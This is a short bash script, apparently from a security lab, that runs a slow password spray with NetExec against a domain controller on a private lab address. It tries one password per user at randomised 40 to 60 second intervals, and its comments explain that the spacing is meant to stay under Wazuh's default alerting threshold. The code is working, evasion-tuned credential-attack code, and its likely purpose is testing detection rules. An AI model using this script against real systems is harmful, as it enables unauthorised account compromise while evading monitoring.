#!/usr/bin/env bash
#
# Attack A: slow password spray  (MITRE T1110.003)
#
# One password is tried against every account, 40 to 60 seconds apart, with one
# fresh connection per attempt. Spacing the attempts out keeps the volume under
# Wazuh's default aggregate threshold, which is exactly what makes a real spray
# hard to catch with the out-of-the-box rules.
#
# One attempt per NetExec invocation is deliberate: NetExec 1.3.0 reuses a single
# TCP connection across a user list, and Windows Server 2025 drops that connection
# after the first failed auth, so a plain `-u users.txt` resets on every attempt
# after the first.
#
# Usage: ./slow_spray.sh <password> [users_file]
# The spray password is passed at runtime, so no credential is committed to the repo.
# Run from the Kali attacker on the lab network.

DC=10.10.10.10
PASSWORD="${1:?usage: ./slow_spray.sh <password> [users_file]}"
USERS="${2:-../wordlists/users.txt}"

while read -r user; do
    [ -z "$user" ] && continue
    nxc smb "$DC" -u "$user" -p "$PASSWORD"
    sleep $((RANDOM % 21 + 40))   # 40 to 60 seconds between attempts
done < "$USERS"
